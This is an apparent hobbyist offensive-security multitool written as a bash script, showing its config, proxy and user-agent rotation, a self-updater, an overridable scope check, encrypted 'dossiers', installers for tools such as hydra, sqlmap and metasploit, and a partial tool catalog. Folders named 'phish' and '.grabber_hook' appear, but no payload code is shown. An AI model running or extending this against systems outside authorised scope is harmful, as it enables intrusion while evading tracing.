#!/usr/bin/env bash
# ================================================================
#  TR4GIX MULTITOOL v9.0
#  WORK ON TERMUX, LINUX AND WINDOWS
#  made by TR4GIX
#  follow @TR4GIX on youtube
# ================================================================
VERSION="9.0"
R='\033[1;31m'; G='\033[1;32m'; Y='\033[1;33m'; B='\033[1;34m'
C='\033[1;36m'; M='\033[1;35m'; W='\033[1;37m'; D='\033[0m'; DIM='\033[2m'
SESS_START=$(date +%s)

case "$(uname -s)" in
  Linux) if [ -n "$PREFIX" ] && [[ "$PREFIX" == *com.termux* ]]; then OS=termux; else OS=linux; fi;;
  Darwin) OS=mac;; MINGW*|MSYS*|CYGWIN*) OS=windows;; *) OS=linux;; esac
[ "$OS" = windows ] && PY=python || PY=python3

BASE="$HOME/tr4gix-mt"; LOOT="$BASE/loot"; WL="$BASE/wordlists"; PH="$BASE/phish"
LG="$BASE/logs"; DZR="$BASE/dossiers"; CFG="$BASE/config"; SCOPE="$BASE/scope.txt"
PROXY_LIST="$BASE/proxies.txt"; PROXY_DEAD="$BASE/.proxies_dead"; TARGETS="$BASE/targets.txt"
DOMAINS="$BASE/domains.txt"; PLUGDIR="$BASE/plugins"; HOOK="$BASE/.grabber_hook"; TOOLS="$BASE/tools"
DT="$BASE/dork_templates.txt"
mkdir -p "$LOOT" "$WL" "$PH" "$LG" "$DZR" "$PLUGDIR" "$TOOLS" 2>/dev/null
for f in .shodan_key .nvd_key "$SCOPE" "$PROXY_LIST" "$TARGETS" "$DOMAINS" "$HOOK" "$DT"; do [ -f "$f" ] || : > "$f"; done
if [ ! -f "$CFG" ]; then
  cat > "$CFG" <<'CFGEOF'
THREADS=12
BUDGET=3000
HITS=3
DELAY=0
PROXY=
THEME=neon
SOC_YT=https://youtube.com/@tr4gix?si=ZxYyeUW4SCKUaDh3
SOC_DC=https://discord.gg/Kmtp9TuZnj
UPDATE_URL=https://raw.githubusercontent.com/TR4GIX/TR4GIX-MULTITOOL/main
COL_R=''
COL_G=''
COL_Y=''
COL_B=''
COL_C=''
COL_M=''
COL_W=''
COL_DIM=''
CFGEOF
fi
. "$CFG"
if [ "${UPDATE_URL:-}" = "https://raw.githubusercontent.com/tr4gix/tr4gix-mt/main" ]; then
  UPDATE_URL="https://raw.githubusercontent.com/TR4GIX/TR4GIX-MULTITOOL/main"
fi
# Official links and updater source are fixed here (not editable in Settings).
SOC_YT="https://youtube.com/@tr4gix?si=ZxYyeUW4SCKUaDh3"
SOC_DC="https://discord.gg/Kmtp9TuZnj"
UPDATE_REPO="https://github.com/TR4GIX/TR4GIX-MULTITOOL.git"
UPDATE_URL="https://raw.githubusercontent.com/TR4GIX/TR4GIX-MULTITOOL/main"
YT="$SOC_YT"; DC="$SOC_DC"

theme(){ case "$THEME" in
  mono) R='\033[1m'; G=''; Y=''; B=''; C=''; M=''; W=''; DIM='\033[2m';;
  dark) R='\033[38;5;203m'; G='\033[38;5;114m'; Y='\033[38;5;179m'; B='\033[38;5;75m'
        C='\033[38;5;80m'; M='\033[38;5;176m'; W='\033[38;5;255m'; DIM='\033[2m';;
  *) :;; esac
  [ -n "${COL_R:-}" ] && R="$COL_R"
  [ -n "${COL_G:-}" ] && G="$COL_G"
  [ -n "${COL_Y:-}" ] && Y="$COL_Y"
  [ -n "${COL_B:-}" ] && B="$COL_B"
  [ -n "${COL_C:-}" ] && C="$COL_C"
  [ -n "${COL_M:-}" ] && M="$COL_M"
  [ -n "${COL_W:-}" ] && W="$COL_W"
  [ -n "${COL_DIM:-}" ] && DIM="$COL_DIM"
  :; }
theme

UAS=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36"
     "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36"
     "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0")
ua(){ printf '%s' "${UAS[$((RANDOM % ${#UAS[@]}))]}"; }
UA="$(ua)"

PROXY_IDX=0; PROXY_CUR=""
proxy_next(){
  if [ -s "$PROXY_LIST" ]; then
    local lines n
    if [ -s "$PROXY_DEAD" ]; then lines=$(grep -vxF -f "$PROXY_DEAD" "$PROXY_LIST" 2>/dev/null); else lines=$(cat "$PROXY_LIST"); fi
    n=$(printf '%s\n' "$lines" | grep -c .)
    if [ "$n" -gt 0 ]; then PROXY_IDX=$(( (PROXY_IDX + 1) % n ))
      PROXY_CUR=$(printf '%s\n' "$lines" | sed -n "$((PROXY_IDX+1))p")
      export HTTP_PROXY="$PROXY_CUR" HTTPS_PROXY="$PROXY_CUR" ALL_PROXY="$PROXY_CUR"; return; fi
  fi
  PROXY_CUR="$PROXY"
  [ -n "$PROXY_CUR" ] && export HTTP_PROXY="$PROXY_CUR" HTTPS_PROXY="$PROXY_CUR" || unset HTTP_PROXY HTTPS_PROXY ALL_PROXY
}
proxy_bad(){ [ -n "$PROXY_CUR" ] && { grep -qxF "$PROXY_CUR" "$PROXY_DEAD" 2>/dev/null || echo "$PROXY_CUR" >> "$PROXY_DEAD"; warn "proxy dead: $PROXY_CUR"; }; }
CURL(){
  proxy_next
  if [ -n "$PROXY_CUR" ]; then
    local p="$PROXY_CUR"
    curl -x "$p" --max-time 30 "$@" && return 0
    grep -qxF "$p" "$PROXY_DEAD" 2>/dev/null || echo "$p" >> "$PROXY_DEAD"
    proxy_next
    if [ -n "$PROXY_CUR" ]; then curl -x "$PROXY_CUR" --max-time 30 "$@"; else curl --max-time 30 "$@"; fi
  else
    curl --max-time 30 "$@"
  fi; }

CLEANUP=()
tmpfile(){ local f; f=$(mktemp 2>/dev/null || echo "$LG/tmp.$$.$RANDOM"); CLEANUP+=("$f"); echo "$f"; }
cleanup(){ local f; for f in "${CLEANUP[@]}"; do [ -e "$f" ] && rm -rf "$f" 2>/dev/null; done; }
PH_WATCH=0
trap 'if [ "$PH_WATCH" = 1 ]; then PH_WATCH=0; else echo; cleanup; phish_stop 2>/dev/null; warn "aborted"; exit 130; fi' INT TERM

have(){ command -v "$1" >/dev/null 2>&1; }
need(){ have "$1" || { bad "missing: $1 — run [20] install"; return 1; }; }
pause(){ echo; printf "%b" "  ${DIM}enter…${D}"; read -r _; }
hint(){ echo -e "  ${DIM}↳ $*${D}"; }
ask(){ local v; [ -n "${2:-}" ] && hint "$2"
  read -r -p "$(printf '%b' "  ${C}▸${D} $1: ")" v; echo "$v"; }
is_root(){ [ "$(id -u)" = "0" ]; }
ok(){ echo -e "  ${G}✔${D} $*"; }; bad(){ echo -e "  ${R}✘${D} $*"; }
warn(){ echo -e "  ${Y}!${D} $*"; }; info(){ echo -e "  ${C}›${D} $*"; }
step(){ echo -e "\n${M}▌${D} ${W}$*${D}"; }; ex(){ echo -e "  ${DIM}ex → $*${D}"; }
panel(){ clear; echo -e "${M}╔══════════════════════════════════════════════════════════╗${D}"
  printf "${M}║${D} ${W}%-56s${D} ${M}║${D}\n" "$1"
  echo -e "${M}╚══════════════════════════════════════════════════════════╝${D}"; }
item(){ printf "  ${M}[${W}%s${M}]${D} %s\n" "$1" "$2"; }
back(){ echo; item 0 "back"; }
prompt(){ echo -ne "\n${R}┌──(${W}HACKER㉿TR4GIX${R})─[${C}~/tr4gix-mt${R}]\n${R}└─${W}\$${D} "; }
open_url(){ case $OS in termux) termux-open-url "$1";; linux) xdg-open "$1";;
  mac) open "$1";; windows) start "" "$1";; esac >/dev/null 2>&1; }
notify(){ have termux-notification && termux-notification --title TR4GIX --content "$1" >/dev/null 2>&1; }
pkg_add(){ case $OS in termux) pkg install -y "$@" >/dev/null 2>&1;;
  linux) { sudo apt install -y "$@" || apt install -y "$@"; } >/dev/null 2>&1;;
  mac) brew install "$@" >/dev/null 2>&1;; windows) warn "manual: $*";; esac; }
T(){ if have timeout; then timeout 25 "$@"; else "$@"; fi; }
throttle(){ [ "${DELAY:-0}" -gt 0 ] 2>/dev/null && sleep "$(awk -v d="$DELAY" 'BEGIN{printf "%.3f",(d+rand()*d)/1000}')"; }
_mtime(){ stat -c %Y "$1" 2>/dev/null || stat -f %m "$1" 2>/dev/null || echo 0; }
fmt_time(){ local e; e=$(_mtime "$1"); date -d "@$e" '+%F %T' 2>/dev/null || date -r "$e" '+%F %T' 2>/dev/null || echo "?"; }
human(){ local b=${1:-0}
  if [ "$b" -ge 1048576 ] 2>/dev/null; then awk -v b="$b" 'BEGIN{printf "%.1fM",b/1048576}'
  elif [ "$b" -ge 1024 ] 2>/dev/null; then awk -v b="$b" 'BEGIN{printf "%.1fK",b/1024}'
  else echo "$b"; fi; }
self_path(){ local s=$0; [ -L "$s" ] && s=$(readlink "$s" 2>/dev/null || echo "$0")
  printf '%s/%s' "$(cd "$(dirname "$s")" 2>/dev/null && pwd)" "$(basename "$s")"; }
og(){ CURL -s -A "$(ua)" "$1" | grep -oP "<meta property=\"og:$2\" content=\"\K[^\"]+" | head -1; }
log(){ [ -d "$LG" ] && printf '%s %s\n' "$(date '+%F %T')" "$*" >> "$LG/actions.log" 2>/dev/null; }
bye(){ local el=$(( $(date +%s) - SESS_START )); cleanup; phish_stop 2>/dev/null
  clear; echo; info "session ${el}s · dossiers:$(ls -1 "$DZR" 2>/dev/null | grep -c .) · loot:$(ls -1 "$LOOT" 2>/dev/null | grep -c .)"
  ok "bye"; echo; exit 0; }

scope_check(){ [ -s "$SCOPE" ] || return 0
  local h=$1 l ok=0
  while read -r l; do [ -z "$l" ] && continue; case "$h" in *"$l"*) ok=1;; esac; done < "$SCOPE"
  [ $ok -eq 1 ] && { ok "in scope"; return 0; }
  warn "$h NOT in scope"; local a; a=$(ask "continue? y/N" "y = scan anyway · enter = stop"); [ "$a" = y ]; }

DZ=""
dz_init(){ DZ="$DZR/$(printf '%s' "$1" | tr -c 'a-zA-Z0-9._-' '_')_$(date +%s)"; mkdir -p "$DZ"
  { echo "# $1"; echo "started $(date)"; } > "$DZ/target.md"; log "dossier $DZ"; }
dz_log(){ [ -n "$DZ" ] && printf '\n## %s\n%s\n' "$(date '+%F %T')" "$1" >> "$DZ/notes.md"; }
dz_note(){ [ -z "$DZ" ] || [ ! -d "$DZ" ] && { warn "no dossier open"; pause; return; }
  local t; t=$(ask "note" "example: panel found at /admin"); [ -z "$t" ] && return
  dz_log "$t"; ok noted; pause; }
dz_seal(){ [ -z "$DZ" ] || [ ! -d "$DZ" ] && { warn "no dossier open"; return; }
  hint "everything in the dossier becomes one encrypted archive"
  local p; read -rsp "  ${C}▸${D} password: " p; echo; local t; t=$(tmpfile)
  tar czf "$t" -C "$(dirname "$DZ")" "$(basename "$DZ")" 2>/dev/null
  printf '%s' "$p" | openssl enc -aes-256-cbc -pbkdf2 -iter 300000 -salt -in "$t" -out "$DZ.tar.gz.enc" -pass stdin
  [ -s "$DZ.tar.gz.enc" ] && { rm -rf "$DZ"; ok "$DZ.tar.gz.enc"; }; DZ=""; }

shot(){ local u=$1 o=$2
  if have chromium; then chromium --headless --disable-gpu --no-sandbox --hide-scrollbars --window-size=1280,900 --screenshot="$o" "$u" >/dev/null 2>&1
  elif have chromium-browser; then chromium-browser --headless --disable-gpu --no-sandbox --window-size=1280,900 --screenshot="$o" "$u" >/dev/null 2>&1
  elif have google-chrome; then google-chrome --headless --disable-gpu --no-sandbox --window-size=1280,900 --screenshot="$o" "$u" >/dev/null 2>&1
  elif have wkhtmltoimage; then wkhtmltoimage --width 1280 "$u" "$o" >/dev/null 2>&1
  else return 1; fi
  [ -s "$o" ]; }

owner_match(){ local s; s=$(printf '%s' "$1" | tr 'A-Z' 'a-z' | sed 's/^@//; s/ *$//')
  case "$s" in *tr4gix*|*0sami*) return 0;; esac; return 1; }
owner_screen(){ clear
echo -e "${M}  ████████╗██████╗ ██╗  ██╗ ██████╗ ██╗██╗  ██╗${D}"
echo -e "${M}  ╚══██╔══╝██╔══██╗██║  ██║██╔════╝ ██║╚██╗██╔╝${D}"
echo -e "${C}     ██║   ██████╔╝███████║██║  ███╗██║ ╚███╔╝ ${D}"
echo -e "${B}     ██║   ██║  ██║     ██║╚██████╔╝██║██╔╝ ██╗${D}"
echo -e "${R}  ╔════════════════════════════════════════════════╗"
echo -e "  ║  TARGET LOCKED — IT'S THE OWNER                ║"
echo -e "  ╚════════════════════════════════════════════════╝${D}"
info "alias ${W}TR4GIX${D} · @0sami_king1 · @0sami_kingyt"; pause; }

banner(){ clear
echo -e "${M} ████████╗██████╗ ██╗  ██╗ ██████╗ ██╗██╗  ██╗${D}"
echo -e "${M} ╚══██╔══╝██╔══██╗██║  ██║██╔════╝ ██║╚██╗██╔╝${D}"
echo -e "${C}    ██║   ██████╔╝███████║██║  ███╗██║ ╚███╔╝ ${D}"
echo -e "${C}    ██║   ██╔══██╗╚════██║██║   ██║██║ ██╔██╗ ${D}"
echo -e "${B}    ██║   ██║  ██║     ██║╚██████╔╝██║██╔╝ ██╗${D}"
echo -e "${B}    ╚═╝   ╚═╝  ╚═╝     ╚═╝ ╚═════╝ ╚═╝╚═╝  ╚═╝${D}"
echo -e "        ${Y}m u l t i t o o l${D} ${DIM}v$VERSION${D}"
echo -e "        ${M}made by TR4GIX${D}"
echo -e "        ${R}▶ follow @TR4GIX on youtube${D}"
echo -e "        ${C}WORK ON TERMUX, LINUX AND WINDOWS${D}"
echo -e "        ${DIM}os:$OS delay:${DELAY}ms proxies:$(grep -c . "$PROXY_LIST" 2>/dev/null || echo 0) dossiers:$(ls -1 "$DZR" 2>/dev/null | grep -c . || echo 0)${D}"; }

# ================= UPDATE =================
check_update(){
  [ -z "$UPDATE_URL" ] && { warn "no update url set"; pause; return; }
  info "checking $UPDATE_URL"
  local t remote
  t=$(tmpfile)
  remote=$(CURL -fsSL "$UPDATE_URL/VERSION" 2>/dev/null | head -1 | tr -d '[:space:]')
  CURL -fsSL "$UPDATE_URL/multitool.sh" -o "$t" || {
    bad "download failed — check repository/file"; pause; return;
  }
  [ -z "$remote" ] && remote=$(sed -n 's/^VERSION="\([^"]*\)".*/\1/p' "$t" | head -1)
  [ -n "$remote" ] || { bad "invalid update file (no VERSION)"; pause; return; }
  bash -n "$t" 2>/dev/null || { bad "remote file has syntax errors — not applied"; pause; return; }
  if [ "$remote" = "$VERSION" ]; then ok "up to date (v$VERSION)"; pause; return; fi
  warn "remote v$remote · local v$VERSION"
  local a; a=$(ask "download update? y/N" "backup is written to multitool.sh.bak first")
  [ "$a" = y ] || return
  cp "$0" "$0.bak" || { bad "could not create backup"; pause; return; }
  cp "$t" "$0" && chmod +x "$0" || { cp "$0.bak" "$0" 2>/dev/null; bad "update failed — original restored"; pause; return; }
  log "updated to $remote"; ok "updated — restart (backup: $0.bak)"; pause
}
write_version(){ local d; d=$(dirname "$(self_path)")
  printf '%s\n' "$VERSION" > "$d/VERSION" && ok "$d/VERSION — commit it next to multitool.sh"; pause; }

# ================= DOCTOR =================
doctor(){ panel doctor; hint "checks deps, folders, config, permissions and syntax"
  local n=0 t d
  for t in bash curl python3 openssl jq git; do have "$t" && ok "$t" || { bad "$t missing"; n=$((n+1)); }; done
  for d in "$LOOT" "$WL" "$PH" "$LG" "$DZR" "$PLUGDIR" "$TOOLS"; do [ -d "$d" ] && ok "$d" || { bad "$d missing"; n=$((n+1)); }; done
  [ -w "$BASE" ] && ok "write access" || { bad "no write access in $BASE"; n=$((n+1)); }
  [ -f "$CFG" ] && ok "config present" || bad "config missing"
  bash -n "$0" 2>/dev/null && ok "script syntax" || { bad "script syntax"; n=$((n+1)); }
  echo; [ "$n" -eq 0 ] && ok "all good" || warn "$n problem(s) found"; pause; }

# ================= SOCIAL =================
social(){ panel socials
  item 1 "YouTube  @TR4GIX"; item 2 "Discord  group"; item 3 "copy links"; back
  prompt; read -r c
  case $c in
    1) open_url "$YT"; ok "$YT";;
    2) open_url "$DC"; ok "$DC";;
    3) printf '%s\n%s\n' "$YT" "$DC" | tee "$LOOT/social.txt"; ok saved;;
    0) return;;
  esac; pause; }

# ================= SETUP =================
install_all(){ panel "install dependencies"
  hint "python, nmap, whois, dig, curl, openssl, git, jq, chromium + python libs"
  local a; a=$(ask "continue? y/N" "y = install now"); [ "$a" = y ] || return
  pkg_add python3 python nmap whois dnsutils openssl curl wget git php jq unzip zip chromium
  $PY -m pip install --upgrade requests scapy beautifulsoup4 phonenumbers mmh3 pillow 2>/dev/null
  ok done; pause; }
install_tools(){ panel "install all tools"; warn "big download"
  hint "the classic bundle · for the full store use [21] HACKING TOOLS"
  local a; a=$(ask "continue? y/N" "y = install the bundle"); [ "$a" = y ] || return
  case $OS in
    termux) pkg_add nmap hydra sqlmap nikto gobuster ffuf dnsutils whois openssl python3 git \
             curl wget jq netcat-openbsd tcpdump zip unzip php binutils chromium;;
    linux) pkg_add nmap hydra sqlmap nikto dirb gobuster ffuf masscan dnsutils whois openssl \
            python3 git curl wget jq netcat-openbsd tcpdump aircrack-ng wireshark-cli \
            metasploit-framework exploitdb yt-dlp ffmpeg binutils chromium;;
    mac) pkg_add nmap hydra sqlmap nikto gobuster ffuf masscan whois openssl python3 git curl wget jq yt-dlp ffmpeg;;
    windows) warn "use winget";;
  esac
  $PY -m pip install --upgrade requests scapy phonenumbers dnspython mmh3 pillow 2>/dev/null; ok done; pause; }
check_deps(){ panel "dependency check"; hint "green = present, red = missing"; local t
  for t in python3 curl openssl jq nmap git zip dig chromium; do have "$t" && ok "$t" || bad "$t"; done; pause; }

# ================= SETTINGS =================
cfg_save(){ local k v
  mkdir -p "$LG" 2>/dev/null
  cp "$CFG" "$LG/cfg_$(date +%s%N).conf" 2>/dev/null
  ls -1t "$LG"/cfg_*.conf 2>/dev/null | tail -n +6 | xargs -r rm -f 2>/dev/null
  { printf 'THREADS=%s\nBUDGET=%s\nHITS=%s\nDELAY=%s\nPROXY=%s\nTHEME=%s\n' \
      "$THREADS" "$BUDGET" "$HITS" "$DELAY" "$PROXY" "$THEME"
    for k in R G Y B C M W DIM; do eval "v=\${COL_$k:-}"; printf "COL_%s='%s'\n" "$k" "$v"; done
  } > "$CFG"; }
set_num(){ local n=$1 c=$2 v
  v=$(ask "$n [$c]" "digits only · blank keeps $c")
  case "$v" in "") echo "$c";; *[!0-9]*) warn "digits only — kept $c"; sleep 1; echo "$c";; *) echo "$v";; esac; }
pal_code(){ case $1 in
  1) echo '\033[1;31m';; 2) echo '\033[1;32m';; 3) echo '\033[1;33m';; 4) echo '\033[1;34m';;
  5) echo '\033[1;35m';; 6) echo '\033[1;36m';; 7) echo '\033[1;37m';; 8) echo '\033[2;37m';;
  9) echo '\033[38;5;208m';; 10) echo '\033[38;5;213m';; 11) echo '\033[38;5;141m';; 12) echo '\033[38;5;118m';;
  13) echo '\033[38;5;44m';; 14) echo '\033[38;5;220m';; 15) echo '\033[38;5;197m';; 16) echo '\033[1;97m';;
  esac; }
color_edit(){ local slot=$1 label=$2 cur=$3 c
  panel "colour · $label"
  echo " 1 red     2 green    3 yellow   4 blue"
  echo " 5 magenta 6 cyan     7 white    8 grey"
  echo " 9 orange 10 pink    11 purple  12 lime"
  echo "13 teal   14 gold    15 crimson 16 bold white"
  hint "1-16, or a raw code like \\033[38;5;123m · blank keeps current"
  c=$(ask "choice" "current: $(printf '%b' "$cur")$label$(printf '\033[0m')")
  [ -z "$c" ] && return
  case "$c" in
    [0-9]|1[0-6]) eval "COL_$slot=\$(pal_code $c)";;
    *) eval "COL_$slot='$c'";;
  esac
  theme; cfg_save; ok "saved — applies everywhere"; pause; }
color_menu(){ while :; do panel colours
  printf "  ${M}[${W}1${M}]${D} ok / accent   %b✔ success${D}\n" "$G"
  printf "  ${M}[${W}2${M}]${D} error         %b✘ failed${D}\n" "$R"
  printf "  ${M}[${W}3${M}]${D} warning       %b! careful${D}\n" "$Y"
  printf "  ${M}[${W}4${M}]${D} info          %b› note${D}\n" "$B"
  printf "  ${M}[${W}5${M}]${D} prompt        %b▸ input${D}\n" "$C"
  printf "  ${M}[${W}6${M}]${D} titles        %btitle${D}\n" "$M"
  printf "  ${M}[${W}7${M}]${D} body text     %btext${D}\n" "$W"
  printf "  ${M}[${W}8${M}]${D} dim / hints   %bhint${D}\n" "$DIM"
  hint "type a number to recolour that slot · 9 clears every override"
  back; prompt; read -r c
  case $c in
    1)color_edit G ok "$G";;2)color_edit R error "$R";;3)color_edit Y warning "$Y";;
    4)color_edit B info "$B";;5)color_edit C prompt "$C";;6)color_edit M titles "$M";;
    7)color_edit W text "$W";;8)color_edit DIM dim "$DIM";;
    9)COL_R=;COL_G=;COL_Y=;COL_B=;COL_C=;COL_M=;COL_W=;COL_DIM=;theme;cfg_save;ok "overrides cleared";pause;;
    0)break;;
  esac; done; }
cfg_export(){ local f="$LOOT/settings_$(date +%s).conf"; cp "$CFG" "$f" && ok "$f — keep it, re-import on another device"; pause; }
cfg_import(){ local f; f=$(ask "settings file" "example: ~/tr4gix-mt/loot/settings_1700.conf"); [ -f "$f" ] || { pause; return; }
  hint "the file is sourced — only import files you trust"
  cp "$f" "$CFG"; . "$CFG"
  THEME=${THEME:-neon}; THREADS=${THREADS:-12}; BUDGET=${BUDGET:-3000}; HITS=${HITS:-3}; DELAY=${DELAY:-0}; PROXY=${PROXY:-}
  theme; ok imported; pause; }
settings(){ while :; do panel settings
  printf "  ${M}[${W}1${M}]${D} theme          ${W}%s${D}\n" "$THEME"
  printf "  ${M}[${W}2${M}]${D} threads        ${W}%s${D}\n" "$THREADS"
  printf "  ${M}[${W}3${M}]${D} request budget ${W}%s${D}\n" "$BUDGET"
  printf "  ${M}[${W}4${M}]${D} hit cap        ${W}%s${D}\n" "$HITS"
  printf "  ${M}[${W}5${M}]${D} delay (ms)     ${W}%s${D}\n" "$DELAY"
  printf "  ${M}[${W}6${M}]${D} single proxy   ${W}%s${D}\n" "${PROXY:-(none)}"
  printf "  ${M}[${W}7${M}]${D} colours        ${W}customise${D}\n"
  printf "  ${M}[${W}8${M}]${D} reset all\n"
  printf "  ${M}[${W}9${M}]${D} export settings\n"
  printf "  ${M}[${W}10${M}]${D} import settings\n"
  hint "type the number of a setting, change the value, enter saves it"
  echo; info "${DIM}YouTube, Discord and the update URL are fixed and not listed here${D}"
  back; prompt; read -r c
  case $c in
    1) local t; t=$(ask "theme neon/dark/mono [$THEME]" "neon = original · dark = soft · mono = no colour")
      [ -n "$t" ] && { THEME=$t; COL_R=;COL_G=;COL_Y=;COL_B=;COL_C=;COL_M=;COL_W=;COL_DIM=; theme; cfg_save; ok saved; };;
    2) THREADS=$(set_num threads "$THREADS"); cfg_save;;
    3) BUDGET=$(set_num budget "$BUDGET"); cfg_save;;
    4) HITS=$(set_num "hit cap" "$HITS"); cfg_save;;
    5) DELAY=$(set_num "delay ms" "$DELAY"); cfg_save;;
    6) PROXY=$(ask "single proxy [$PROXY]" "example: http://127.0.0.1:8080 · blank = none"); cfg_save;;
    7) color_menu;;
    8) THREADS=12; BUDGET=3000; HITS=3; DELAY=0; PROXY=; THEME=neon
       COL_R=;COL_G=;COL_Y=;COL_B=;COL_C=;COL_M=;COL_W=;COL_DIM=; theme; cfg_save; ok "defaults restored"; pause;;
    9) cfg_export;;
    10) cfg_import;;
    0) return;;
  esac; done; }

proxy_mgr(){ panel "proxy rotation"; info "$(grep -c . "$PROXY_LIST") proxies"
  item 1 "add"; item 2 "import file"; item 3 "fetch free list"; item 4 "clear dead"; item 5 "test all"; back
  prompt; read -r c
  case $c in
    1) local v; v=$(ask proxy "example: http://45.12.33.1:8080"); [ -n "$v" ] && echo "$v" >> "$PROXY_LIST";;
    2) local f; f=$(ask file "example: ~/proxies.txt — one per line"); [ -f "$f" ] && cat "$f" >> "$PROXY_LIST";;
    3) CURL -s "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000" | grep -E '^[0-9.]+:[0-9]+$' | sed 's#^#http://#' >> "$PROXY_LIST"; sort -u "$PROXY_LIST" -o "$PROXY_LIST";;
    4) : > "$PROXY_DEAD";;
    5) local p; while read -r p; do CURL -s -x "$p" -o /dev/null "https://api.ipify.org" && ok "$p" || echo "$p" >> "$PROXY_DEAD"; done < "$PROXY_LIST";;
  esac; pause; }

scope_edit(){ panel scope; cat "$SCOPE" 2>/dev/null | sed 's/^/  /'
  hint "hosts you are allowed to touch · example: mysite.com"
  local v; v=$(ask "add host (blank=done)" "example: mysite.com or *.mysite.com")
  while [ -n "$v" ]; do echo "$v" >> "$SCOPE"; v=$(ask "add host" "blank = done"); done; pause; }

# ================= FILE VIEWER =================
LASTFILE=""
more_details(){
  local f="${LASTFILE:-}"; [ -f "$f" ] || { warn "no file selected"; return; }
  panel "file details"
  local sz lines
  sz=$(wc -c < "$f" 2>/dev/null); lines=$(wc -l < "$f" 2>/dev/null)
  info "path   $f"
  info "size   $(human "$sz")b ($sz bytes)"
  info "lines  $lines"
  info "mtime  $(fmt_time "$f")"
  info "sha256 $(sha256sum "$f" 2>/dev/null | cut -d' ' -f1)"
  info "type   $(file -b "$f" 2>/dev/null || echo unknown)"
  echo; step "head"; head -8 "$f" 2>/dev/null | sed 's/^/  /'
  echo; step "tail"; tail -8 "$f" 2>/dev/null | sed 's/^/  /'
  echo
  printf "  ${M}[${W}o${M}]${D} open  ${M}[${W}c${M}]${D} copy path  ${M}[${W}0${M}]${D} back\n"
  local c; printf "  ${C}▸${D} "; read -r c
  case "$c" in
    o) open_url "$f";;
    c) if have termux-clipboard-set; then printf '%s' "$f" | termux-clipboard-set; ok copied; else printf '%s' "$f" | xclip -selection clipboard 2>/dev/null && ok copied || warn "no clipboard tool"; fi;;
  esac; }

view_file(){
  local f=$1; [ -f "$f" ] || { bad "gone: $f"; return 1; }
  LASTFILE="$f"
  if have less; then less -R "$f"; echo; more_details; return 0; fi
  local total p=1 c
  total=$(wc -l < "$f" 2>/dev/null || echo 0)
  while :; do
    panel "view $(basename "$f")"
    sed -n "${p},$((p+39))p" "$f" | sed 's/\x1b\[[0-9;]*m//g'
    echo; info "lines $p-$((p+39)) of $total"
    printf "  ${M}[${W}m${M}]${D} more  ${M}[${W}a${M}]${D} rest  ${M}[${W}d${M}]${D} MORE DETAILS ABOUT FILE  ${M}[${W}0${M}]${D} back\n"
    printf "  ${C}▸${D} "; read -r c
    case "$c" in
      m) if [ $((p+40)) -le "$total" ]; then p=$((p+40)); else warn "end of file"; fi;;
      a) sed -n "$((p+40)),\$p" "$f" | sed 's/\x1b\[[0-9;]*m//g'; pause; break;;
      d) more_details;;
      *) break;;
    esac
  done; }

recent_files(){ while :; do panel "recent files"
  local i=1 f list
  list=$(find "$LOOT" "$DZR" "$LG" -type f 2>/dev/null | while read -r f; do printf '%s\t%s\n' "$(_mtime "$f")" "$f"; done | sort -rn | cut -f2 | head -25)
  [ -z "$list" ] && { info "nothing yet — run a tool first"; pause; return; }
  while read -r f; do [ -f "$f" ] || continue
    printf "  ${M}[${W}%s${M}]${D} %-42.42s %8s\n" "$i" "$(basename "$f")" "$(human "$(wc -c < "$f")")"
    i=$((i+1)); done <<< "$list"
  hint "pick a number to open it · d inside the viewer shows full details"
  back; prompt; local c; read -r c
  [ "$c" = 0 ] && break
  f=$(printf '%s\n' "$list" | sed -n "${c}p"); [ -n "$f" ] && view_file "$f"
done; }

dz_dash(){ panel "dossier dashboard"; local i=1 d n
  for d in $(ls -1t "$DZR" 2>/dev/null | head -15); do
    n=$(find "$DZR/$d" -type f 2>/dev/null | grep -c .)
    printf "  ${M}[${W}%s${M}]${D} %-38.38s ${DIM}%s file(s)${D}\n" "$i" "$d" "$n"
    i=$((i+1))
  done
  [ "$i" -eq 1 ] && { info "none yet — run recon or audit"; pause; return; }
  hint "read only overview · open one from Extras [3]"; pause; }

dz_open(){ [ -d "$DZ" ] || { warn "no dossier"; return; }
  panel "dossier $(basename "$DZ")"
  sed 's/^/  /' "$DZ/target.md" 2>/dev/null
  echo; ls -1 "$DZ" 2>/dev/null | sed 's/^/  /'
  local c; c=$(ask "file name (blank = back)" "example: recon.txt"); [ -n "$c" ] && [ -f "$DZ/$c" ] && view_file "$DZ/$c"; }

dz_list(){ while :; do panel dossiers
  local i=1 d list
  list=$(ls -1t "$DZR" 2>/dev/null | head -20)
  [ -z "$list" ] && { info "none — run recon, grab or audit"; pause; return; }
  while read -r d; do printf "  ${M}[${W}%s${M}]${D} %s\n" "$i" "$d"; i=$((i+1)); done <<< "$list"
  back; prompt; local c; read -r c
  [ "$c" = 0 ] && break
  d=$(printf '%s\n' "$list" | sed -n "${c}p"); [ -n "$d" ] && { DZ="$DZR/$d"; dz_open; }
done; }

# ================= HACKING TOOLS =================
HT_DB=$(cat <<'E'
recon|nmap|pkg|nmap|nmap|port and service scanner
recon|masscan|pkg|masscan|masscan|very fast port scanner
recon|whois|pkg|whois|whois|domain registration records
recon|dnsutils|pkg|dnsutils|dig|dig, nslookup and friends
recon|subfinder|git|https://github.com/projectdiscovery/subfinder|dir|passive subdomain discovery
recon|httpx|git|https://github.com/projectdiscovery/httpx|dir|http probing for live hosts
recon|nuclei|git|https://github.com/projectdiscovery/nuclei|dir|template based vuln scanner
recon|whatweb|git|https://github.com/urbanadventurer/WhatWeb|dir|cms and tech fingerprinting
recon|theharvester|git|https://github.com/laramies/theHarvester|dir|emails and hosts from public sources
recon|dnsrecon|git|https://github.com/darkoperator/dnsrecon|dir|dns enumeration suite
recon|sublist3r|git|https://github.com/aboul3la/Sublist3r|dir|subdomain enumeration
web|sqlmap|pkg|sqlmap|sqlmap|sql injection exploitation
web|nikto|pkg|nikto|nikto|web server misconfig scanner
web|gobuster|pkg|gobuster|gobuster|dir and vhost brute force
web|ffuf|pkg|ffuf|ffuf|fast web fuzzer
web|dirb|pkg|dirb|dirb|classic directory brute force
web|wfuzz|pip|wfuzz|wfuzz|generic web fuzzer
web|xsser|pip|xsser|xsser|xss detection and exploitation
